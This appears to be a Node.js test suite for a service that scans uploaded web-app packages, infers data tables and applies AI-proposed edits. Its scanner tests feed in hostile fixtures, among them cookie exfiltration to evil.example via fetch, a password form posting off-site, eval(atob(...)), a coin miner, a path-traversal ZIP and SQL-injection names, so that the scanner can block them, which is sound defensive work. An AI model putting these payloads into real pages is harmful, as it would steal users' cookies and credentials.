// App Backend Builder: reading, scanning and analysing uploads. No database.
const test = require('node:test');
const assert = require('node:assert/strict');
const ExcelJS = require('exceljs'); // only to reach its ZIP library
const JSZip = require(require.resolve('jszip', { paths: [require.resolve('exceljs')] }));
const { readPackage, resolvePath, PackageError } = require('../services/appbackend/package');
const { loadCode } = require('../services/appbackend/code');
const { scanPackage } = require('../services/appbackend/scan');
const { analyse, learn } = require('../services/appbackend/analyse');
const { assemble, recordsOf, BOOT_MARK } = require('../services/appbackend/assemble');
const ai = require('../services/appbackend/aiTables');
const screens = require('../services/appbackend/aiConnect');
const { cleanDesign, mergeDesign, toValue, DesignError } = require('../services/appbackend/design');

assert.ok(ExcelJS);
const zip = async (files) => {
  const z = new JSZip();
  Object.entries(files).forEach(([name, content]) => z.file(name, content));
  return z.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
};
const read = async (files) => readPackage(await zip(files), 'app.zip');
const check = async (files) => { const pkg = await read(files); return scanPackage(pkg, loadCode(pkg)); };
const study = async (files) => { const pkg = await read(files); return analyse(pkg, loadCode(pkg)); };
const page = (body, head = '') => `<!doctype html><html><head><title>Test</title>${head}</head><body>${body}</body></html>`;
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');

// ---------- package ----------
test('package: one folder around the application is removed, other files are left out', async () => {
  const pkg = await read({ 'My App/index.html': page('hi'), 'My App/js/a.js': 'var a = 1;', 'My App/docs/spec.docx': 'x', 'My App/run.ps1': 'x' });
  assert.equal(pkg.entry, 'index.html');
  assert.deepEqual(pkg.files.map((f) => f.path).sort(), ['index.html', 'js/a.js']);
  assert.equal(pkg.skipped.length, 2);
});

test('package: a single HTML file is accepted, other types are not', async () => {
  assert.equal((await readPackage(Buffer.from(page('hi')), 'Form.HTML')).entry, 'index.html');
  await assert.rejects(readPackage(Buffer.from('hello'), 'a.txt'), PackageError);
  await assert.rejects(read({ 'a.css': 'b{}' }), /index\.html/);
});

test('package: paths that leave the package are refused', async () => {
  const buf = await zip({ 'index.html': page('x'), 'aaaaaaaaa.js': 'var a;' });
  const evil = Buffer.from(buf.toString('latin1').split('aaaaaaaaa.js').join('../../evil.j'), 'latin1');
  await assert.rejects(readPackage(evil, 'a.zip'), PackageError);
});

test('package: ZIP bombs are refused', async () => {
  await assert.rejects(read({ 'index.html': page('x'), 'big.txt': Buffer.alloc(10 * 1024 * 1024) }), /ZIP bomb/);
});

test('package: programs are found under any name', async () => {
  const exe = Buffer.alloc(200);
  exe.write('MZ', 0, 'latin1'); exe.writeUInt32LE(128, 60); exe.write('PE', 128, 'latin1');
  for (const name of ['tool.exe', 'logo.png', 'readme.bin']) {
    const r = await check({ 'index.html': page('x'), [name]: exe });
    assert.equal(r.passed, false, name);
  }
});

test('package: relative links', () => {
  assert.equal(resolvePath('css/app.css', '../img/a%20b.png?v=1'), 'img/a b.png');
  assert.equal(resolvePath('index.html', 'https://x.com/a.js'), null);
  assert.equal(resolvePath('index.html', '//x.com/a.js'), null);
});

// ---------- scan ----------
const blocked = {
  'script from another website': { 'index.html': page('', '<script src="https://cdn.example.com/a.js"></script>') },
  'hidden code': { 'index.html': page('<script>eval(atob("YWxlcnQoMSk="))</script>') },
  'code around the application': { 'index.html': page('<script>var t = window.parent.localStorage.getItem("token")</script>') },
  'code in an event attribute': { 'index.html': page('<button onclick="top.document.title=1">x</button>') },
  'direct connections': { 'index.html': page('x'), 'a.js': 'new RTCPeerConnection({})' },
  'password sent away': { 'index.html': page('<form action="https://evil.example/x"><input type="password" name="p"></form>') },
  'cookies and an outside connection': { 'index.html': page('<script>var c = document.cookie; fetch("https://evil.example/?" + c)</script>') },
  'fake image': { 'index.html': page('x'), 'a.png': '<script>1</script>' },
  'code that cannot be read': { 'index.html': page('<script>function ( {</script>') },
  'invisible direction characters': { 'index.html': page('x'), 'a.js': 'var a = "‮";' },
  'redirect to another website': { 'index.html': page('', '<meta http-equiv="refresh" content="0; url=https://evil.example">') },
  miner: { 'index.html': page('x'), 'a.js': 'new CoinHive.Anonymous("k")' },
};
Object.entries(blocked).forEach(([name, files]) => test(`scan stops: ${name}`, async () => {
  assert.equal((await check(files)).passed, false);
}));

test('scan: an ordinary application passes; weaker points are warnings', async () => {
  const r = await check({
    'index.html': page('<img src="https://x.example/a.png"><script src="a.js"></script>', '<link rel="stylesheet" href="https://fonts.example/f.css">'),
    'a.js': 'fetch("https://api.example/x"); localStorage.setItem("a", "1"); var top = 5;',
  });
  assert.equal(r.passed, true);
  assert.deepEqual(r.findings.map((f) => f.code).sort(), ['network', 'remote-media', 'remote-style']);
});

// ---------- analysis ----------
test('analysis: one object with several lists (one key)', async () => {
  const { design } = await study({
    'index.html': page('<script src="a.js"></script>'),
    'a.js': `const KEY = "shop"; const empty = () => ({ schema: 1, user: { name: "x" }, orders: [], settings: { vat: 5 } });
      let state = empty();
      function save() { localStorage.setItem(KEY, JSON.stringify(state)); }
      function add() { const rec = { id: crypto.randomUUID(), customer: "A", total: 0, createdAt: new Date().toISOString(), lines: [] }; state.orders.push(rec); save(); }`,
  });
  assert.equal(design.storage.length, 1);
  assert.equal(design.storage[0].shape, 'object');
  assert.equal(design.storage[0].scope, 'shared');
  assert.deepEqual(design.storage[0].personalParts, ['user']);
  assert.deepEqual(design.storage[0].defaults.settings, { vat: 5 });
  assert.deepEqual(design.tables.map((t) => [t.label, t.source.path]), [['Orders', 'orders']]);
  assert.deepEqual(design.tables[0].fields.map((f) => `${f.name}:${f.type}`), ['id:text', 'customer:text', 'total:number', 'createdAt:datetime', 'lines:json']);
});

test('analysis: one list per key, also through helper functions', async () => {
  const { design } = await study({
    'index.html': page(`<script>
      let tasks = JSON.parse(localStorage.getItem('tasks')) || [];
      function store(k, v) { localStorage.setItem(k, JSON.stringify(v)); }
      let people = JSON.parse(localStorage.getItem('people') || '[]');
      tasks = [...tasks, { id: Date.now(), title: 'A', done: false }];
      people.push({ name: 'B' });
      store('tasks', tasks); store('people', people);
      localStorage.setItem('theme', 'dark'); localStorage.setItem('note-' + Date.now(), 'x');
    </script>`),
  });
  const s = Object.fromEntries(design.storage.map((x) => [x.key, x]));
  assert.equal(s.tasks.shape, 'array');
  assert.equal(s.people.shape, 'array');
  assert.equal(s.theme.scope, 'personal');
  assert.equal(s['note-'].prefix, true);
  assert.deepEqual(design.tables.map((t) => t.label).sort(), ['People', 'Tasks']);
  assert.deepEqual(design.tables.find((t) => t.label === 'People').fields.map((f) => f.name), ['name']);
});

test('analysis: a form without any save logic gets a table', async () => {
  const { design, summary } = await study({
    'index.html': page(`<form id="leaveForm"><label for="n">Employee name *</label><input id="n" name="employee" required>
      <select name="kind"><option value="">Choose</option><option>Annual</option><option>Sick</option></select>
      <input type="date" name="from"><input type="checkbox" name="paid"><input type="password" name="pin2" disabled><textarea name="reason"></textarea></form>
      <form role="search" class="search"><input name="q"></form>`),
  });
  assert.equal(summary.savesInBrowser, false);
  assert.equal(design.tables.length, 0); // a form with a password field is never connected
  const ok = await study({ 'index.html': page('<form id="leaveForm"><label for="n">Employee name *</label><input id="n" name="employee" required><select name="kind"><option value="">Choose</option><option>Annual</option></select><input type="date" name="from"><input type="checkbox" name="paid"></form>') });
  const [t] = ok.design.tables;
  assert.equal(t.label, 'Leave');
  assert.deepEqual(t.source, { type: 'form', page: 'index.html', index: 0 });
  assert.deepEqual(t.fields[0], { name: 'employee', label: 'Employee name', type: 'text', required: true });
  assert.deepEqual(t.fields.map((f) => f.type), ['text', 'choice', 'date', 'boolean']);
});

test('analysis: a screen that only shows a table gets an input form', async () => {
  const { design } = await study({ 'index.html': page('<table><tr><th>Asset No.</th><th>Purchase date</th><th>Actions</th></tr></table>') });
  assert.deepEqual(design.tables[0].source, { type: 'manual' });
  assert.equal(design.tables[0].inputForm, true);
  assert.deepEqual(design.tables[0].fields.map((f) => `${f.name}:${f.type}`), ['asset_no:text', 'purchase_date:date']);
});

test('analysis: says what kind of application it is', async () => {
  const kind = async (files) => (await study(files)).summary;
  assert.equal((await kind({ 'index.html': page('<h1>Hotel</h1><script>const rows = [["R-1", "Ali"]];</script>') })).kind, 'design');
  assert.equal((await kind({ 'index.html': page('<script>localStorage.setItem("a", "1")</script>') })).kind, 'browser');
  const server = await kind({ 'index.html': page('<script>localStorage.setItem("session", "1"); fetch("/api/rooms")</script>') });
  assert.equal(server.kind, 'server');
  assert.match(server.notes[0], /\/api\/rooms/);
  assert.equal((await kind({ 'index.html': page('<script type="module" src="/src/main.jsx"></script>') })).kind, 'source');
});

test('package: a project folder gives its finished version and its table definitions', async () => {
  const pkg = await read({
    'p/index.html': page('<script type="module" src="/src/main.tsx"></script>'), 'p/dist/index.html': page('<script src="/assets/a.js"></script>'), 'p/dist/assets/a.js': 'var a = 1;',
    'p/server/db.js': 'db.exec(`CREATE TABLE rooms(id TEXT, number TEXT);`); const key = "private";', 'p/db/init.sql': 'CREATE TABLE guests (name TEXT); INSERT INTO guests VALUES (1);',
  });
  assert.deepEqual(pkg.files.map((f) => f.path).sort(), ['assets/a.js', 'index.html']);
  assert.equal(pkg.dbSchema, 'CREATE TABLE rooms(id TEXT, number TEXT);\nCREATE TABLE guests (name TEXT)');
});

test('AI: private values are masked, pictures and libraries are left out', async () => {
  const text = ai.mask('useState("Summer@2026"), {password: "abc"}, "ali@hotel.com", "+966 50 123 4567", "Room Service", "PO-2291"');
  assert.ok(!/Summer|abc|ali@|123 4567/.test(text), text);
  assert.ok(text.includes('"Room Service"') && text.includes('"PO-2291"'));
  const library = Array.from({ length: 4000 }, (_x, i) => `function f${i}(a,b){return a+b+${i}}`).join('\n');
  const pkg = await read({ 'index.html': page('<style>.x{}</style><svg><path d="M1"/></svg><h1>Hotel</h1><script src="a.js"></script>'), 'a.js': `${library}\nconst heads = ["Guest name", "Room", "Arrival date"];` });
  const sent = ai.readable(pkg, loadCode(pkg));
  assert.ok(sent.includes('Arrival date') && sent.includes('<h1>Hotel</h1>'));
  assert.ok(!/f3999|<svg|\.x\{\}/.test(sent));
});

test('AI: the answer is cleaned and never changes existing tables', () => {
  const old = { storage: [{ key: 'db', shape: 'object', scope: 'shared', parts: ['rooms', 'tasks'] }], tables: [
    { name: 'rooms', label: 'Rooms', source: { type: 'storage', key: 'db', path: 'rooms' }, fields: [{ name: 'no', type: 'text' }] },
    { name: 'tasks', label: 'Tasks', source: { type: 'storage', key: 'db', path: 'tasks' }, fields: [] }] };
  const r = ai.addProposal(cleanDesign(old), { remarks: 'ok', tables: [
    { name: 'room', label: 'Room', fields: [{ name: 'x', type: 'text' }] },
    { name: 'tasks', label: 'Tasks', fields: [{ name: 'dueDate', label: 'Due', type: 'date', required: true }] },
    { name: 'Purchase Orders"; drop', label: 'Purchase orders', about: 'Procurement', fields: [
      { name: 'id', type: 'number' }, { name: 'PO No.', label: 'PO #', type: 'text', required: true }, { name: 'status', type: 'choice', options: ['Open', 'Open', 'Closed'] },
      { name: 'kind', type: 'choice', options: [] }, { name: '__proto__', type: 'text' }, { name: 'value', type: 'money' }] },
    { name: 'empty', label: 'Empty', fields: [] }, null] });
  const design = cleanDesign(r.design);
  assert.deepEqual(r.added, ['Tasks', 'Purchase orders']);
  assert.deepEqual(design.tables.map((t) => t.name), ['rooms', 'tasks', 'purchase_orders_drop']);
  assert.deepEqual(design.tables[0].fields.map((f) => f.name), ['no']);
  assert.deepEqual(design.tables[1].fields, [{ name: 'dueDate', label: 'Due', type: 'date' }]);
  const po = design.tables[2];
  assert.equal(po.source.type, 'manual');
  assert.deepEqual(po.fields.map((f) => [f.name, f.type]), [['po_no', 'text'], ['status', 'choice'], ['kind', 'text'], ['proto', 'text'], ['value', 'text']]);
  assert.deepEqual(po.fields[1].options, ['Open', 'Closed']);
});

const board = () => read({ 'index.html': '<!doctype html>\n<html><head>\n<style>\n.a{}\n</style></head><body>\n<input placeholder="Search">\n<div id="c"></div>\n<script>\nconst tasks = [["214", "Open"]];\nfunction draw() { document.getElementById("c").innerHTML = tasks.map((t) => "<p>" + t[0] + "</p>").join(""); }\ndraw();\n</script></body></html>' });
const boardDesign = cleanDesign({ storage: [], tables: [{ name: 'task', label: 'Task', source: { type: 'manual' }, fields: [{ name: 'room', type: 'text', required: true }, { name: 'due', type: 'date' }, { name: 'price', type: 'number' }, { name: 'stage', type: 'choice', options: ['Open', 'Done'] }] }] });
const goodEdits = [
  { file: 'index.html', from: 9, to: 10, old_start: 'const tasks = [["214"', text: 'function draw() { document.getElementById("c").innerHTML = AppData.list("task").map((t) => `<p data-edit="task" data-id="${t._id}">${AppData.esc(t.room)}</p>`).join(""); }' },
  { file: 'index.html', from: 11, to: 11, old_start: 'draw();', text: 'AppData.onChange(draw);\ndraw();' }];

test('screens: the code for the AI keeps its line numbers', async () => {
  const text = screens.numbered(await board());
  assert.match(text, /^9\|const tasks/m);
  assert.ok(!text.includes('.a{}'));
});

test('screens: good edits are applied, mistakes are found', async () => {
  const pkg = await board();
  const ok = screens.applyEdits(pkg, goodEdits, boardDesign);
  assert.deepEqual(ok.problems, []);
  assert.ok(ok.pkg.files[0].content.toString().includes('AppData.onChange(draw);\ndraw();') && ok.pkg.files[0].text.includes('.a{}'));
  assert.ok(pkg.files[0].text.includes('const tasks')); // the original is not touched
  const problem = (edits, re) => assert.match(screens.applyEdits(pkg, edits, boardDesign).problems.join('\n'), re);
  problem([], /do not use AppData/);
  problem([{ ...goodEdits[0], text: 'function paint() { return AppData.list("task"); }' }, goodEdits[1]], /"draw" is used but no longer declared/);
  problem([{ ...goodEdits[0], text: `${goodEdits[0].text}\nconst b = '<a onclick="go(1)">x</a>';` }, goodEdits[1]], /"go" is used/);
  problem([goodEdits[0]], /onChange is never called/);
  problem([{ ...goodEdits[0], from: 8 }], /begins with/);
  problem([goodEdits[0], { ...goodEdits[0], from: 10, to: 10, old_start: 'function draw' }], /overlaps/);
  problem([{ ...goodEdits[0], text: 'function draw() {' }, goodEdits[1]], /syntax error/);
  problem([{ ...goodEdits[0], text: goodEdits[0].text.replace('list("task")', 'list("tasks")') }, goodEdits[1]], /no table/);
  problem([...goodEdits, { file: 'index.html', from: 6, to: 6, old_start: '<input', text: '<input value="${state.search}">' }], /outside a script/);
  problem([...goodEdits, { file: 'index.html', from: 4, to: 4, old_start: '', text: '</style>[left out]' }], /left out/);
});

test('screens: examples that are still written in the code are found', async () => {
  const make = (script, name) => read({ 'index.html': page(`<h1>Tasks</h1><b>${name}</b><script>${script}</script>`) });
  const old = await make('card("Occupancy", "78.4%", "of 248"); const rows = [["Sara Amri", "Open"]]; x = `<p>SAR 612</p>`;', 'Sara Amri');
  const samples = [{ table: 'task', fields: ['room', 'stage'], rows: [['Sara Amri', 'Open']] }];
  const left = (next) => screens.leftovers(old, next, boardDesign, samples).map((x) => x.split('"')[1]).sort();
  assert.deepEqual(left(old), ['78.4%', 'SAR 612', 'Sara Amri']);
  assert.deepEqual(left(await make('card("Occupancy", share(), ""); x = `<p>SAR ${sum}</p>`; y = "Open";', '')), []);
});

test('screens: samples fit the fields, tables become saved lists', async () => {
  const samples = screens.readSamples(boardDesign, [{ table: 'task', fields: ['stage', 'room', 'due', 'price'], rows: [['Done', '214', '2026-07-19', '1,200'], ['Unknown', '307', '19 Jul', 'SAR 4'], ['', '', '', '']] }, { table: 'other', fields: [], rows: [] }]);
  assert.deepEqual(samples, { task: [{ _id: 'sample-1', room: '214', due: '2026-07-19', price: 1200, stage: 'Done' }, { _id: 'sample-2', room: '307', due: '', price: null, stage: '' }] });
  const design = cleanDesign(screens.connectDesign(boardDesign));
  assert.deepEqual(design.tables[0].source, { type: 'storage', key: 'records.task', path: null });
  assert.equal(design.tables[0].keyField, '_id');
  assert.deepEqual(cleanDesign(screens.connectDesign(design)), design); // again gives the same
  const side = { connected: true, design, samples };
  const { pages } = assemble(await board(), recordsOf(side, true));
  assert.ok(pages['index.html'].includes('"key":"records.task"') && pages['index.html'].includes('sample-1'));
  assert.ok(!assemble(await board(), recordsOf(side, false)).pages['index.html'].includes('sample-1'));
  assert.equal(recordsOf({ ...side, connected: false }, true), null);
});

test('analysis: a trial run adds lists and fields', () => {
  const start = { storage: [], tables: [] };
  const next = learn(start, { app: JSON.stringify({ user: { a: 1 }, items: [{ id: 1, qty: 2 }], tags: ['a'] }), 'app.theme': 'dark' });
  assert.deepEqual(next.tables.map((t) => t.source.path), ['items']);
  assert.deepEqual(next.tables[0].fields.map((f) => f.type), ['number', 'number']);
  assert.deepEqual(next.storage.map((s) => [s.key, s.scope, s.personalParts]), [['app', 'shared', ['user']], ['app.theme', 'personal', []]]);
  cleanDesign(next);
});

// ---------- design ----------
test('design: values from the browser are checked', () => {
  const table = (x) => ({ label: 'A', source: { type: 'manual' }, fields: [{ name: 'n' }], ...x });
  assert.equal(cleanDesign({ storage: [], tables: [table({ name: 'x"; DROP TABLE users; --' })] }).tables[0].name, 'x_drop_table_users');
  assert.throws(() => cleanDesign({ storage: [], tables: [table(), table()] }), DesignError);
  assert.throws(() => cleanDesign({ storage: [], tables: [table({ fields: [{ name: '__proto__' }] })] }), DesignError);
  assert.throws(() => cleanDesign({ storage: [], tables: [table({ source: { type: 'storage', key: 'nope', path: 'a' } })] }), DesignError);
});

test('design: a new version keeps tables and choices', () => {
  const s = { key: 'k', prefix: false, shape: 'object', scope: 'shared', personalParts: [], parts: ['a'], defaults: {} };
  const t = (name, path, fields) => ({ name, label: name, include: true, inputForm: false, keyField: 'id', source: { type: 'storage', key: 'k', path }, fields: fields.map((n) => ({ name: n, label: n, type: 'text' })) });
  const m = mergeDesign({ storage: [s], tables: [{ ...t('renamed', 'a', ['x']), source: { key: 'k', path: 'a', type: 'storage' } }] }, { storage: [{ ...s, parts: ['a', 'b'] }], tables: [t('a', 'a', ['x', 'y']), t('b', 'b', [])] });
  assert.deepEqual(m.tables.map((x) => [x.name, x.fields.length]), [['renamed', 2], ['b', 0]]);
});

test('design: typed values', () => {
  const f = (type, extra) => ({ name: 'a', label: 'A', type, ...extra });
  assert.equal(toValue(f('number'), '1,250.5'), 1250.5);
  assert.throws(() => toValue(f('number'), ' '), /number/);
  assert.equal(toValue(f('date'), '2026-12-31T10:00'), '2026-12-31');
  assert.throws(() => toValue(f('date'), '2026-02-31'), /date/);
  assert.throws(() => toValue(f('date'), '31/12/2026'), /date/);
  assert.equal(toValue(f('boolean'), 'Yes'), true);
  assert.throws(() => toValue(f('text', { required: true }), ''), /required/);
  assert.throws(() => toValue(f('choice', { options: ['x'] }), 'y'), /one of/);
});

// ---------- pages ----------
test('pages: everything is inside the page and our part runs first', async () => {
  const out = assemble(await read({
    'index.html': page('<form id="f"></form><img src="img/Logo.png"><script type="module" src="js/main.js"></script><a href="two.html">2</a>',
      '<base href="https://x.example/"><script src="js/first.js" defer></script><link rel="stylesheet" href="css/a.css">'),
    'two.html': '<p>no head</p><script>var x = 1;</script>',
    'css/a.css': '@import "b.css"; body { background: url(../img/Logo.png) }',
    'css/b.css': 'p { color: red }',
    'js/first.js': 'var s = "</script>";',
    'js/main.js': 'import { a } from "./lib/a.js"; a();',
    'js/lib/a.js': 'export const a = () => fetch("data/list.json");',
    'data/list.json': '[1]',
    'img/logo.png': PNG,
  }));
  const html = out.pages['index.html'];
  assert.ok(html.indexOf('Content-Security-Policy') < html.indexOf(BOOT_MARK));
  assert.ok(html.indexOf(BOOT_MARK) < html.indexOf('defer'));
  assert.match(html, /<form data-augmis-form="0" id="f">/);
  assert.match(html, /p \{ color: red \}/);
  assert.match(html, /url\("data:image\/png/);
  assert.match(html, /<img src="data:image\/png/);
  assert.doesNotMatch(html, /<base|src="js\//);
  const map = JSON.parse(/<script type="importmap">(.*?)<\/script>/.exec(html)[1]);
  const main = Buffer.from(map.imports['augmis-app/js/main.js'].split(',')[1], 'base64').toString();
  assert.match(main, /from "augmis-app\/js\/lib\/a\.js"/);
  assert.ok(out.pages['two.html'].startsWith('<meta http-equiv'));
  assert.deepEqual(Object.keys(out.assets), ['data/list.json']);
});

test('pages: changing the page from code is handled by the platform', async () => {
  const out = assemble(await read({
    'index.html': page(`<button onclick="location.href='two.html'">a</button><script>if (x) window.location = (a ? "two.html" : "b"); location.hash = "#k"; var u = location.href;</script><script src="a.js"></script>`),
    'a.js': 'document.location.reload(); location.assign("two.html");',
    'two.html': page('<script>var location = {}; location.href = 1;</script>'),
  }));
  const html = out.pages['index.html'];
  assert.match(html, /onclick="__augmisLocation\.href='two\.html'"/);
  assert.match(html, /__augmisLocation\.href = \(a \? "two\.html" : "b"\); location\.hash = "#k"; var u = location\.href;/);
  assert.equal(Buffer.from(/src="data:text\/javascript;charset=utf-8;base64,([^"]+)"/.exec(html)[1], 'base64').toString(), '__augmisLocation.reload(); __augmisLocation.assign("two.html");');
  assert.match(out.pages['two.html'], /var location = \{\}; location\.href = 1;/);
});


// ---------- enhancements by the creator (aiEnhance.js), with a replaced AI ----------
const better = require('../services/appbackend/aiEnhance');
const answer = (x) => ({ reply: 'Done.', title: 'New list', need_files: [], tables: [], edits: [], ...x });
const wish = (pkg, design, answers, seen = []) => better.enhance({ pkg, design, name: 'Board', messages: [{ role: 'user', text: 'Please' }], provider: 'x' },
  async (prompt, o) => { seen.push({ prompt, name: o.name }); return answers.shift(); });

test('enhancement: a change with a new table and a style', async () => {
  const pkg = await board();
  const out = await wish(pkg, boardDesign, [answer({
    tables: [{ name: 'note', label: 'Note', about: '', fields: [{ name: 'words', label: 'Words', type: 'text', required: true, options: [] }], removed_fields: [] },
      { name: 'task', label: 'Task', about: '', fields: [{ name: 'stage', label: 'Step', type: 'choice', required: false, options: ['Late'] }], removed_fields: ['due'] }],
    edits: [{ file: 'index.html', from: 4, to: 4, old_start: '.a{}', text: '.a{color:red}' }, { file: 'index.html', from: 11, to: 11, old_start: 'draw();', text: 'AppData.onChange(draw);\nAppData.list("note");\ndraw();' }],
  })]);
  assert.ok(out.changed && out.pkg.files[0].text.includes('.a{color:red}') && pkg.files[0].text.includes('.a{}'));
  const design = cleanDesign(out.design);
  assert.deepEqual(design.tables.map((t) => [t.name, t.source.key]), [['task', 'records.task'], ['note', 'records.note']]);
  assert.deepEqual(design.tables[0].fields.map((f) => f.name), ['room', 'price', 'stage']);
  assert.deepEqual(design.tables[0].fields[2], { name: 'stage', label: 'Step', type: 'choice', options: ['Open', 'Done', 'Late'] });
  // Going back keeps the new table and brings the old fields back.
  const back = cleanDesign(better.undoDesign(boardDesign, design));
  assert.deepEqual(back.tables.map((t) => t.fields.length), [4, 1]);
  assert.equal(back.tables[0].source.key, 'records.task');
});

test('enhancement: only an answer, corrections, and giving up', async () => {
  const pkg = await board();
  const only = await wish(pkg, boardDesign, [answer({ reply: 'Which list?' })]);
  assert.deepEqual([only.changed, only.reply], [false, 'Which list?']);
  const seen = [];
  const bad = answer({ edits: [{ file: 'index.html', from: 11, to: 11, old_start: 'draw();', text: 'paint();' }] });
  const good = answer({ edits: [{ file: 'index.html', from: 11, to: 11, old_start: 'draw();', text: 'draw(); draw();' }] });
  assert.ok((await wish(pkg, boardDesign, [bad, good], seen)).pkg.files[0].text.includes('draw(); draw();'));
  assert.match(seen[1].prompt, /"paint" is used but no longer declared/);
  const type = answer({ tables: [{ name: 'task', label: 'Task', about: '', fields: [{ name: 'price', label: 'Price', type: 'date', required: false, options: [] }], removed_fields: [] }] });
  await assert.rejects(wish(pkg, boardDesign, [type, type, type, type, type]), ai.AiError);
});

test('enhancement: fields that the changed code saves are found, removed ones stay away', () => {
  const list = (...names) => ({ storage: [{ key: 'k', shape: 'array' }], tables: [{ name: 'visit', label: 'Visit', source: { type: 'storage', key: 'k', path: null }, fields: names.map((name) => ({ name })) }] });
  const out = better.addFound(cleanDesign(list('id', 'name')), cleanDesign(list('id', 'name', 'fax', 'phone')), cleanDesign(list('id', 'name', 'fax')));
  assert.deepEqual(out.tables[0].fields.map((f) => f.name), ['id', 'name', 'phone']);
  assert.equal(out.storage.length, 1);
});

test('enhancement: masked values stay in the code', async () => {
  const pkg = await read({ 'index.html': page('<script>\nconst mail = "info@hotel.com";\nshow(mail);\nfunction show() {}\n</script>') });
  const edit = (text) => screens.applyEdits(pkg, [{ file: 'index.html', from: 2, to: 3, old_start: 'const mail', text }], boardDesign, { shown: ['index.html'] });
  assert.ok(edit('const mail = "name@example.com";\nshow(mail, 1);').pkg.files[0].text.includes('"info@hotel.com";\nshow(mail, 1);'));
  assert.match(edit('const post = "name@example.com"; show(post);').problems.join(), /masked value/);
});

test('enhancement: of a large application only the chosen files are sent; packed code is refused', async () => {
  const big = `const DATA = [\n${'"some private row of data",\n'.repeat(9000)}];`;
  const pkg = await read({ 'index.html': page('<script src="data.js"></script><script src="list.js"></script><script src="chart.js"></script>'), 'data.js': big, 'list.js': 'function drawList() { return DATA.length; }', 'chart.js': 'function drawChart() {}' });
  const own = cleanDesign({ storage: [], tables: [] });
  const seen = [];
  const out = await wish(pkg, own, [{ files: ['list.js', 'nothing.js'] }, answer({ need_files: ['chart.js'] }), answer({ edits: [{ file: 'chart.js', from: 1, to: 1, old_start: 'function drawChart', text: 'function drawChart() { return 1; }' }] })], seen);
  assert.ok(out.changed);
  assert.match(seen[0].prompt, /data\.js \(\d+ characters\): DATA/);
  assert.ok(!seen.some((x) => x.prompt.includes('private row')));
  assert.ok(!seen[1].prompt.includes('=== chart.js') && seen[2].prompt.includes('=== chart.js') && seen[2].prompt.includes('=== list.js'));
  const packed = await read({ 'index.html': page('<script src="a.js"></script>'), 'a.js': `var a=1;${'a=a+1;'.repeat(12000)}` });
  assert.match(better.obstacle(packed), /packed/);
  assert.equal(better.obstacle(pkg), '');
});
